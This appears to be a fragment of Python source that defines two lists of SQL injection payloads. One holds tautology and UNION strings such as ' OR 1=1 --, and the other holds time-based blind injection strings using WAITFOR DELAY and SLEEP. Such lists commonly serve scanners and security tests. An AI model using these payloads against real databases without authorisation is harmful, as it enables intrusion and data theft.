payloads = [
    "' OR 1=1 --",
    "' OR 'a'='a",
    "' UNION SELECT NULL --",
    "' AND 1=2 --",
    "' OR 1=1#",
]

time_payloads = [
    "'; WAITFOR DELAY '0:0:5'--",
    "' OR SLEEP(5)--",
]